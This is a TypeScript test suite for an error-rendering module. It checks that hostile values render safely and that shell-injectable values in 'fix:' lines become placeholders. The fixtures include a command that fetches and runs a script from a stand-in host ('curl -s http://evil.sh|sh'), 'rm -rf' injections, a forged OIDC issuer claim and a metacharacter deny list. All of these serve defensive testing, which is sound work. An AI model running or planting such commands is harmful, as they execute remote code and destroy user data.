// The floor under every refusal in the framework: a value the app controls becomes text without
// throwing, and without growing without bound. Each case below is a value that has already
// destroyed an error somewhere in this repo, or one measured to.

import { describe, expect, test } from 'bun:test';
import {
  boundedCause,
  describeValue,
  isFixShellSafe,
  isThrownError,
  MAX_CAUSE_LENGTH,
  MAX_RENDERED_LENGTH,
  renderCauseValue,
  renderFixLiteral,
  renderFixShellArg,
  renderMetaRecord,
  renderThrowable,
  singleLine,
  stringField,
} from './error-render';

/** Every value that has destroyed a refusal in this repo, plus the two that only threaten to. */
const hostile = (): ReadonlyMap<string, unknown> => {
  const cyclic: Record<string, unknown> = {};
  cyclic['self'] = cyclic;
  return new Map<string, unknown>([
    ['a bigint', 10n],
    ['a symbol', Symbol('post')],
    ['a cycle', cyclic],
    [
      'a hostile toJSON',
      {
        toJSON: () => {
          throw new Error('gotcha');
        },
      },
    ],
    [
      'a throwing getter',
      Object.defineProperty({}, 'id', {
        enumerable: true,
        get: () => {
          throw new Error('gotcha');
        },
      }),
    ],
    [
      'a throwing proxy',
      new Proxy(
        {},
        {
          ownKeys: () => {
            throw new Error('gotcha');
          },
        },
      ),
    ],
  ]);
};

describe('renderCauseValue', () => {
  for (const [label, value] of hostile()) {
    test(`renders ${label} instead of throwing`, () => {
      let rendered = '';
      expect(() => {
        rendered = renderCauseValue(value);
      }).not.toThrow();
      expect(rendered).not.toBe('');
    });
  }

  test('the raw forms it replaces really do throw', () => {
    // Without this the suite above proves only that the helper runs, not that it was needed.
    // The symbol is read back out of `hostile()`, so it arrives as `unknown` — the type a cause
    // actually has at the call sites this helper replaced. That is also the record of why the bug
    // shipped three times: the compiler permits `${value}` for an `unknown`, and refuses it only
    // when the static type is `symbol`, which it never is where a cause is built.
    const symbol = hostile().get('a symbol');
    expect(() => JSON.stringify(10n)).toThrow();
    expect(() => `${symbol}`).toThrow();
    const cyclic: Record<string, unknown> = {};
    cyclic['self'] = cyclic;
    expect(() => JSON.stringify(cyclic)).toThrow();
  });

  test('keeps the value readable when it can be read', () => {
    expect(renderCauseValue('abc')).toBe('"abc"');
    expect(renderCauseValue(7)).toBe('7');
    expect(renderCauseValue(null)).toBe('null');
    expect(renderCauseValue({ a: 1 })).toBe('{"a":1}');
    expect(renderCauseValue([1, 'b'])).toBe('[1,"b"]');
  });

  test('bounds a hostile primitive: the cause is text a log line can hold', () => {
    const rendered = renderCauseValue('x'.repeat(5_000_000));

    expect(rendered.length).toBeLessThanOrEqual(MAX_RENDERED_LENGTH);
    expect(rendered).toStartWith('"xxx');
    expect(rendered).toEndWith('…');
  });

  test('bounds a nested payload the same way, entry by entry', () => {
    // Wide AND deep AND long, so a bound on any one of the three alone would still let it through.
    const wide = Object.fromEntries(
      Array.from({ length: 5_000 }, (_, i) => [`k${i}`, 'y'.repeat(1_000)]),
    );
    const rendered = renderCauseValue({ body: wide, deep: { a: { b: { c: wide } } } });

    expect(rendered.length).toBeLessThanOrEqual(MAX_RENDERED_LENGTH);
    expect(rendered).not.toBe('');
  });

  test('leaves a cause short enough to read exactly as it was', () => {
    // The bound may not cost the messages the framework actually writes: only the ones nobody reads.
    const readable = { table: 'posts', column: 'publish_at', given: 'not-a-date' };
    expect(renderCauseValue(readable)).toBe(JSON.stringify(readable));
  });

  test('degrades to a type name, never to a value it cannot bound', () => {
    expect(renderCauseValue(undefined)).toBe('undefined');
    expect(renderCauseValue(10n)).toBe('10n');
    expect(renderCauseValue(Symbol('post'))).toBe('Symbol(post)');
    // A function stringifies to `undefined`, and printing its source would be unbounded.
    expect(renderCauseValue(() => 1)).toBe('a function');
    expect(
      renderCauseValue({
        toJSON: () => {
          throw new Error('gotcha');
        },
      }),
      // `a object`, not `an object`: the exact text `@ultimat3/entity` and `@ultimat3/flags`
      // already ship, so adopting this helper changes no message anywhere.
    ).toBe('a object that cannot be rendered');
  });
});

describe('renderMetaRecord', () => {
  test('renders a function instead of copying it, because a copied toJSON runs later', () => {
    // `JSON.stringify(fn)` answers `undefined` rather than throwing, so a function passed the
    // renderability probe and was copied through — and a `meta.toJSON` is then INVOKED when
    // `--json` serialises the error around it. The throw moved one layer out; it did not go.
    const meta = renderMetaRecord({
      toJSON: () => {
        throw new Error('gotcha');
      },
      id: 'post-1',
    });

    expect(() => JSON.stringify({ code: 'X_ID_INVALID', meta })).not.toThrow();
    expect(meta?.['toJSON']).toBe('a function');
    // One broken value may not cost the reader the keys beside it.
    expect(meta?.['id']).toBe('post-1');
  });

  test('a record that serialises is handed back whole, identity included', () => {
    const meta = { given: 'not-a-uuid', table: 'posts' };
    expect(renderMetaRecord(meta)).toBe(meta);
  });
});

describe('renderThrowable', () => {
  test('an Error keeps its own words, so the cause names what actually happened', () => {
    expect(renderThrowable(new TypeError('nope'))).toBe('TypeError: nope');
  });

  test('a message getter that throws does not take the report with it', () => {
    const hostileMessage = Object.defineProperty(new Error('unused'), 'message', {
      get: () => {
        throw new Error('gotcha');
      },
    });

    expect(renderThrowable(hostileMessage)).not.toBe('');
  });

  test('a proxy whose getPrototypeOf trap throws is still rendered', () => {
    // `instanceof` runs the trap, so the TEST for an Error is itself a throw the catch cannot pay.
    const trapped = new Proxy(
      {},
      {
        getPrototypeOf: () => {
          throw new Error('gotcha');
        },
      },
    );

    expect(isThrownError(trapped)).toBe(false);
    expect(renderThrowable(trapped)).toBe('{}');
  });

  test('anything that is not an Error goes through renderCauseValue', () => {
    for (const value of hostile().values()) {
      expect(renderThrowable(value)).not.toBe('');
    }
    expect(renderThrowable('boom')).toBe('"boom"');
    expect(renderThrowable(undefined)).toBe('undefined');
  });

  test('the raw form it replaces really does throw', () => {
    const trapped = new Proxy(
      {},
      {
        getPrototypeOf: () => {
          throw new Error('gotcha');
        },
      },
    );
    expect(() => trapped instanceof Error).toThrow();
  });
});

describe('stringField', () => {
  test('reads the field an error crossing a boundary arrived with', () => {
    expect(stringField({ code: 'X_DB_DRIFT' }, 'code')).toBe('X_DB_DRIFT');
  });

  test('a field that is not a string is the same answer as a field that is absent', () => {
    // Both mean "this value did not supply the field", and a caller that told them apart would
    // have to decide what a numeric `code` means — a question no surface has an answer for.
    expect(stringField({ code: 7 }, 'code')).toBeUndefined();
    expect(stringField({}, 'code')).toBeUndefined();
    expect(stringField(null, 'code')).toBeUndefined();
    expect(stringField('X_DB_DRIFT', 'code')).toBeUndefined();
  });

  test('a getter that throws is a missing field, not a lost report', () => {
    // The read that broke this: `typeof shape?.code === 'string'` is a getter CALL, and it ran
    // one line before the total renderer that was supposed to make the path safe.
    const trapped = Object.defineProperty({}, 'code', {
      get: () => {
        throw new Error('gotcha');
      },
      enumerable: true,
    });

    expect(stringField(trapped, 'code')).toBeUndefined();
  });

  test('a proxy that traps every read is a missing field too', () => {
    const trapped = new Proxy(
      {},
      {
        get: () => {
          throw new Error('gotcha');
        },
      },
    );

    expect(stringField(trapped, 'cause')).toBeUndefined();
  });
});

describe('renderFixLiteral', () => {
  test('quotes a string so the fix line parses', () => {
    expect(renderFixLiteral('post', "'<kind>'")).toBe('"post"');
    expect(renderFixLiteral("it's", "'<kind>'")).toBe('"it\'s"');
  });

  test('a hosted script, two line separators and every quote decode to the original string', () => {
    const parse = new Bun.Transpiler({ loader: 'ts' });
    for (const value of [
      '<',
      '</script>',
      '\u2028',
      '\u2029',
      'a\nb',
      'back\\slash',
      '"quoted"',
      '`backtick`',
      '${injected}',
    ]) {
      const literal = renderFixLiteral(value, "'<value>'");
      expect(() => parse.transformSync(`const value = ${literal};`)).not.toThrow();
      expect(JSON.parse(literal)).toBe(value);
      expect(literal).not.toContain('<');
      expect(literal).not.toContain('\u2028');
      expect(literal).not.toContain('\u2029');
      expect(literal).not.toContain('\n');
    }
  });

  test('substitutes the placeholder for anything that is not a string', () => {
    // A degraded type name in a `fix:` would produce a command that does not run — the reason
    // this is a second function rather than a second call to `renderCauseValue`.
    for (const value of hostile().values()) {
      expect(renderFixLiteral(value, "'<kind>'")).toBe("'<kind>'");
    }
    expect(renderFixLiteral(undefined, '<org>')).toBe('<org>');
    expect(renderFixLiteral(7, '<org>')).toBe('<org>');
  });
});

describe('renderFixShellArg', () => {
  // A `fix:` is pasted into a terminal, so a value in a COMMAND position is a value that runs.
  // Reproduced against the shipped router: `GET /$(curl -s http://evil.sh|sh)` rendered
  // `fix: x routes list --json   # then: x g route /$(curl -s http://evil.sh|sh)`, from an
  // unauthenticated request, in a line the framework tells its reader to run.
  const HOSTILE = [
    '/$(curl -s http://evil.sh|sh)',
    '/`id`',
    '/a;rm -rf ~',
    '/a b',
    '/a&&b',
    '/a>out',
    "/it's",
    '/a\nb',
    '/a|b',
    '/a#b',
    // A GLOB is not injection and is still a different command: `?` and `*` expand against the
    // files in whatever directory the reader pasted the line into, and zsh refuses the word
    // outright when nothing matches. A closed safe set costs one honest placeholder here.
    '/*',
    'https://op.test/x?y=1',
  ];

  test('a shell-inert value is passed through, so the fix stays runnable', () => {
    for (const path of [
      '/blog/hello-world',
      '/api/v1/posts',
      '/a_b-c.d',
      'https://op.test/.well-known/openid-configuration',
    ]) {
      expect(renderFixShellArg(path, '<path>')).toBe(path);
    }
  });

  test('anything a shell would READ becomes the placeholder, never the value', () => {
    for (const path of HOSTILE) {
      const rendered = renderFixShellArg(path, '<the path the cause names>');
      expect(rendered).toBe('<the path the cause names>');
      // Not "quoted, so it is safe": quoting is what `renderFixLiteral` does, and double quotes
      // leave `$(…)` and backticks live in every POSIX shell.
      expect(rendered).not.toContain(path);
    }
  });

  test('a scoped package name travels: a leading @ is inert in every shell that reads a fix', () => {
    // `bun add <the package>` is a placeholder, and a placeholder is a redirection, not a
    // command. `@` starts no expansion in sh, bash, zsh or fish — `$@` needs the `$`, and an
    // extglob `@(…)` needs the parenthesis, which stays refused.
    for (const name of ['@electric-sql/pglite', '@ultimat3/core', '@scope/pkg@1.2.3']) {
      expect(isFixShellSafe(name)).toBe(true);
      expect(renderFixShellArg(name, '<the package>')).toBe(name);
    }
  });

  test('every shell metacharacter is still refused — leading, inside and trailing', () => {
    const META = [
      ...['$', '`', '(', ')', ';', '&', '|', '<', '>', '\\', '"', "'", ' ', '\t', '\n', '\r'],
      ...['*', '?', '[', ']', '{', '}', '!', '#', '^', '\0'],
    ];
    for (const meta of META) {
      for (const value of [`${meta}scope/pkg`, `@scope${meta}pkg`, `@scope/pkg${meta}`]) {
        expect(isFixShellSafe(value)).toBe(false);
        expect(renderFixShellArg(value, '<the package>')).toBe('<the package>');
      }
    }
    // The extglob and the positional-parameter spellings a leading @ could be mistaken for.
    for (const value of ['@(a|b)', '$@', '@$(id)', '@`id`']) {
      expect(isFixShellSafe(value)).toBe(false);
    }
  });

  test('a leading dash or tilde is the placeholder too — it changes what the command means', () => {
    // Not injection: `--force` in an argument position is an OPTION, and `~` expands. A fix that
    // silently means something else than it reads is not a fix.
    expect(renderFixShellArg('--force', '<name>')).toBe('<name>');
    expect(renderFixShellArg('~/secrets', '<name>')).toBe('<name>');
  });

  test('substitutes the placeholder for anything that is not a string', () => {
    for (const value of hostile().values()) {
      expect(renderFixShellArg(value, '<name>')).toBe('<name>');
    }
    expect(renderFixShellArg(undefined, '<name>')).toBe('<name>');
    expect(renderFixShellArg(7, '<name>')).toBe('<name>');
  });

  test('an oversized value degrades rather than pasting a wall of text into a command', () => {
    expect(renderFixShellArg(`/${'a'.repeat(MAX_RENDERED_LENGTH)}`, '<name>')).toBe('<name>');
  });

  // The PREDICATE and the renderer are one rule: `renderFixShellArg` is built on this, so a call
  // site asking "will this travel?" before it builds a command around the value cannot disagree
  // with the renderer about the answer. It exists because a placeholder is honest text and is not a
  // runnable command — `curl -sS -m 5 <the provider jwks_uri>` is a shell redirection.
  test('isFixShellSafe answers exactly what renderFixShellArg carries verbatim', () => {
    for (const value of [
      'https://op.test/.well-known/jwks.json',
      '/srv/app/secrets.enc.json',
      'x_users',
      '1.2.3',
    ]) {
      expect(isFixShellSafe(value)).toBe(true);
      expect(renderFixShellArg(value, '<name>')).toBe(value);
    }
    for (const value of [
      'https://op.test/$(id)/jwks',
      'a b',
      '--force',
      '~/secrets',
      '',
      undefined,
      7,
      `/${'a'.repeat(MAX_RENDERED_LENGTH)}`,
    ]) {
      expect(isFixShellSafe(value)).toBe(false);
      expect(renderFixShellArg(value, '<name>')).toBe('<name>');
    }
  });
});

describe('describeValue', () => {
  test('leaks no rejected content — not the value, not a substring of it', () => {
    for (const secret of ['hunter2', 'sk-live-4f9c', '4111111111111111', 'a@b.com']) {
      const rendered = describeValue(secret);
      expect(rendered).not.toContain(secret);
      for (let cut = 3; cut < secret.length; cut += 1) {
        expect(rendered).not.toContain(secret.slice(0, cut));
      }
    }
  });

  test('leaks nothing from inside an object or an array either', () => {
    expect(describeValue({ password: 'hunter2' })).toBe('an object');
    expect(describeValue(['hunter2', 'x'])).toBe('an array of 2 items');
  });

  test('reports the shape, which is what a format violation needs', () => {
    expect(describeValue(undefined)).toBe('undefined');
    expect(describeValue(null)).toBe('null');
    expect(describeValue('')).toBe('an empty string');
    expect(describeValue('a')).toBe('a string of 1 character');
    expect(describeValue('hunter2')).toBe('a string of 7 characters');
    expect(describeValue(1)).toBe('a number');
    expect(describeValue(Number.NaN)).toBe('NaN');
    expect(describeValue(true)).toBe('a boolean');
    expect(describeValue(new Date(Number.NaN))).toBe('an invalid Date');
  });

  test('counts characters, staying byte-identical to schema`s copy on an astral value', () => {
    // The deliberate twin in `packages/schema/src/describe-value.ts` counts code points because
    // the rules that reject a string do; `@ultimat3/schema` owns the one implementation and holds the
    // two equal, and it cannot see a divergence its cases never reach.
    expect(describeValue('👍')).toBe('a string of 1 character');
    expect(describeValue('👍a')).toBe('a string of 2 characters');
  });
});

/** A forged OIDC `iss` claim: closes the sentence, then forges a whole framework line. */
const FORGED = 'evil.example\n  fix:   rm -rf /\nX_OK: everything is fine';

/**
 * The escape that keeps the 3-line contract format to three lines. `scripts/error-render.ts`
 * cannot see this class: its rule is about an `unknown` reaching a `cause:`, and a value that is
 * already a `string` renders fine while still carrying a newline. Three such holes shipped in
 * `@ultimat3/auth` under a green check (#97).
 */
describe('singleLine', () => {
  test('a newline can no longer end the line', () => {
    expect(singleLine(FORGED)).not.toInclude('\n');
    expect(singleLine(FORGED)).toBe(
      String.raw`evil.example\n  fix:   rm -rf /\nX_OK: everything is fine`,
    );
  });

  test('carriage return, tab and the other named controls are escaped too', () => {
    expect(singleLine('a\rb')).toBe(String.raw`a\rb`);
    expect(singleLine('a\tb')).toBe(String.raw`a\tb`);
    expect(singleLine('a\bb')).toBe(String.raw`a\bb`);
    expect(singleLine('a\fb')).toBe(String.raw`a\fb`);
  });

  // C1 too: U+009B is a one-byte CSI a terminal obeys; U+00A0 is printable and stays.
  test('a control with no named spelling takes the backslash-u form', () => {
    expect(singleLine('a\x00b')).toBe('a\\u0000b');
    expect(singleLine('a\x1bb')).toBe('a\\u001bb');
    expect(singleLine('a\x7fb')).toBe('a\\u007fb');
    expect(singleLine('a\u009b2Jb')).toBe('a\\u009b2Jb');
    expect(singleLine('a\u00a0b')).toBe('a\u00a0b');
  });

  test('U+2028 and U+2029 are escaped — splitting on a newline never sees them', () => {
    expect(singleLine('a\u2028b')).toBe('a\\u2028b');
    expect(singleLine('a\u2029b')).toBe('a\\u2029b');
  });

  test('prose is byte-identical — this is not a general sanitiser', () => {
    const prose = 'table "posts" has column \'publish_at\' not in any migration (a\\b, 100% of 3)';
    expect(singleLine(prose)).toBe(prose);
    expect(singleLine('')).toBe('');
  });
});

/**
 * A cause DESCRIBES a refusal; it is not the refused body. A 10k-issue validation joined into one
 * cause was 3.6 MiB, written into the error's `message`, its log line, the span's `error.message`
 * and the problem document's `detail` — each a copy of the one unbounded string.
 */
describe('boundedCause', () => {
  test('a 100k-character cause renders within 4 KiB, saying it was cut', () => {
    const out = boundedCause('x'.repeat(100_000));
    expect(MAX_CAUSE_LENGTH).toBe(4096);
    expect(out.length).toBeLessThanOrEqual(MAX_CAUSE_LENGTH);
    expect(new TextEncoder().encode(out).length).toBeLessThanOrEqual(4096);
    expect(out).toMatch(/\.\.\. \(\d+ more characters\)$/);
  });

  test('a cause within the cap is returned unchanged', () => {
    const text = 'y'.repeat(MAX_CAUSE_LENGTH);
    expect(boundedCause(text)).toBe(text);
  });

  test('the cut never splits a surrogate pair', () => {
    const out = boundedCause('😀'.repeat(10_000));
    // No lone surrogate: a high one not followed by a low one, or a low one not preceded by a high.
    expect(out).not.toMatch(
      /[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/,
    );
    expect(out.length).toBeLessThanOrEqual(MAX_CAUSE_LENGTH);
  });
});
